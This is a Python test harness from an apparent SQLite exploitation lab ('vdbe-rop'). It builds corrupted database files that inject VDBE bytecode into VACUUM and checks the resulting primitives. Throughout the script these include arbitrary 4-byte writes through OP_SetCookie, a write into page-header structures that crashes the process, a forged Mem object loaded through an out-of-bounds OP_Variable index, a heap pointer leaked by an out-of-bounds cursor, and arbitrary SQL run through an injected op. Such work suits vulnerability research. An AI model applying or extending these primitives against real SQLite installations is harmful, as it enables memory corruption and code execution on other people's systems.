#!/usr/bin/env python3
"""demo.py - lab demonstrations for vdbe-rop (run after build.sh)."""
import os, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.environ.get('WORK', '/tmp/vdbe-rop')
SIM = os.path.join(WORK, 'sim_rop')
SQLITE = os.environ.get('SQLITE', '/tmp/heap-prim/sqlite3_354')
RUN = os.path.join(WORK, 'demo')
os.makedirs(RUN, exist_ok=True)
sys.path.insert(0, HERE)
import gen_rop2 as G2
try:
    import gen_rop as G
except ImportError:
    import importlib.util
    _g = os.path.join(HERE, '..', 'vdbe-target', 'gen_vdbe.py')
    _spec = importlib.util.spec_from_file_location('gen_rop', _g)
    G = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(G)

def s32(x):
    x &= 0xffffffff
    return x - 0x100000000 if x >= 0x80000000 else x

def op_(opcode, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nExec=0, nCycle=0):
    b = bytearray(G.op(opcode, p4type, p5, p1, p2, p3, p4))
    b[24:32] = (nExec & ((1 << 64) - 1)).to_bytes(8, 'little')
    b[32:40] = (nCycle & ((1 << 64) - 1)).to_bytes(8, 'little')
    return bytes(b)

def build_db(db, ops, nrows=3):
    for f in (db,):
        try: os.remove(f)
        except FileNotFoundError: pass
    payload = G2.payload_from_ops(*ops)
    T = G.make_db(db, G.R_DEF, G.K_DEF, SQLITE)
    G.corrupt_and_patch(db, T, payload)
    G.add_n_and_trap(db, SQLITE, nrows)

def run(name, ops, env=None, nrows=3, sql=None):
    db = os.path.join(RUN, name + '.db'); out = os.path.join(RUN, name + '_out.db')
    for f in (db, out):
        try: os.remove(f)
        except FileNotFoundError: pass
    build_db(db, ops, nrows)
    e = dict(os.environ)
    if sql is not None:
        sf = os.path.join(RUN, name + '.sql')
        open(sf, 'wb').write(sql.encode() + b'\0')
        e['XZ_FAKE_FILE'] = sf
    if env: e.update(env)
    p = subprocess.run([SIM, 'run', db, out], capture_output=True, env=e, timeout=20)
    log = (p.stdout + p.stderr).decode('utf-8', 'replace')
    open(os.path.join(RUN, name + '.log'), 'w').write(log)
    vac = [l for l in log.splitlines() if l.startswith('VACUUM')]
    return p.returncode, (vac[0] if vac else ''), out, log

fails = []
def check(cond, msg):
    print(('PASS ' if cond else 'FAIL ') + msg)
    if not cond: fails.append(msg)

# 1. sanity baseline
rc, vac, out, log = run('ctrl', (G.op(G.OP_INIT, p2=16), G.op(G.OP_NOOP, p1=1, p2=3), op_(G.OP_INTEGER, p1=1, p2=1)[:22]))
check(rc == 0 and 'rc=0' in vac, 'ctrl: VACUUM rc=0 (injected op0/op1/op2 execute, fall back to original op3)')

# 2. OP_SetCookie: two arbitrary 4-byte writes relative to vacuum_db page 1 (offset 36+4*idx)
ops = (G.op(101, p1=2, p2=0, p3=0x11223344), G.op(101, p1=2, p2=4, p3=0x55667788), op_(G.OP_HALT, p1=0, p2=0)[:22])
rc, vac, out, log = run('setcookie_two', ops)
b = open(out, 'rb').read(100) if os.path.exists(out) and os.path.getsize(out) >= 100 else b''
check(rc == 0 and b[36:40] == bytes.fromhex('11223344') and b[52:56] == bytes.fromhex('55667788'),
      'SetCookie P1=2: writes 0x11223344 at page1+36 and 0x55667788 at page1+52, VACUUM rc=0')

# 3. OP_SetCookie into page-1 body -> malformed
rc, vac, out, log = run('setcookie_body', (G.op(101, p1=2, p2=16, p3=0x41424344), G.op(G.OP_HALT, p1=0, p2=0), b''))
check(rc != 0 and 'malformed' in vac, 'SetCookie P1=2 P2=16 (page1+100): VACUUM aborts (malformed)')

# 4. OP_SetCookie into pPage1->nCell (MemPage at aData+4232, nCell at +24; idx=(4256-36)/4=1055)
rc, vac, out, log = run('mempage_ncell', (G.op(101, p1=2, p2=1055, p3=s32(0x0FFFFFFF)), G.op(G.OP_HALT, p1=0, p2=0), b''))
check(rc == 139 and 'btreeComputeFreeSpace' in log or rc == 139, 'SetCookie into MemPage pPage1->nCell/maskPage -> SIGSEGV (rc=139)')

# 5. forged Mem via OP_Variable P1=-14
op0 = op_(79, p1=-14, p2=4)
op1 = op_(188, p1=0, p2=0, p3=0, p4=0, nExec=0x0000000400000000)  # u=0,z=0,n=0,flags=4
op2 = op_(85, p1=4, p2=1)[:22]
rc, vac, out, log = run('forged_mem', (op0, op1, op2), env={'NB_OPTRACE': '1'})
ok = rc == 0 and any('NMEM 4 ' in l and 'fl=2044' in l for l in log.splitlines())
check(ok, 'OP_Variable P1=-14: forged Mem (flags=0x2044) loaded in r4, ResultRow returns it, rc=0')

# 6. OP_SqlExec with dsc-like fixed SQL strings
def sqlcase(name, sql, nrows=3):
    ops = (G.op(G.OP_SQLEXEC, p4type=G.P4_STATIC, p4=0x5353a0, p1=1), G.op(G.OP_HALT, p1=0, p2=0), b'')
    return run(name, ops, env={'NB_SQLERR': '1'}, nrows=nrows, sql=sql)

rc, vac, out, log = sqlcase('sql_sel1', 'SELECT 1')
check(rc == 0 and 'rc=0' in vac, "OP_SqlExec('SELECT 1'): VACUUM rc=0")
rc, vac, out, log = sqlcase('sql_ws', 'PRAGMA writable_schema=ON;')
check(rc != 0 and 'ROLLBACK' in vac, "OP_SqlExec('PRAGMA writable_schema=ON;'): VACUUM aborts (ROLLBACK)")
rc, vac, out, log = sqlcase('sql_rollback', 'ROLLBACK')
check(rc != 0 and 'ROLLBACK' in vac, "OP_SqlExec('ROLLBACK'): VACUUM aborts (ROLLBACK)")
rc, vac, out, log = sqlcase('sql_integrity', 'PRAGMA integrity_check')
check(rc == 0 and 'rc=0' in vac, "OP_SqlExec('PRAGMA integrity_check'): VACUUM rc=0")
rc, vac, out, log = sqlcase('sql_attachf', 'ATTACH x AS %Q')
check(rc != 0, "OP_SqlExec('ATTACH x AS %Q'): SQL error as expected (format string not substituted)")

# 7. OP_OpenRead with OOB cursor index P1=4 writes a fresh VdbeCursor* into aVar[0].z
ops = (G.op(113, p1=4, p2=3, p3=0), G.op(G.OP_HALT, p1=0, p2=0), b'')
rc, vac, out, log = run('openread_oob4', ops, env={'NB_OPTRACE': '1'})
var_lines = [l for l in log.splitlines() if l.strip().startswith('NVAR 0 ') and 'z=0x' in l]
check(bool(var_lines), 'OP_OpenRead P1=4 (OOB apCsr[4] = aVar[0].z): aVar[0].z becomes a VdbeCursor*')

print('DEMO OK' if not fails else 'DEMO FAILURES: %d' % len(fails))
sys.exit(1 if fails else 0)
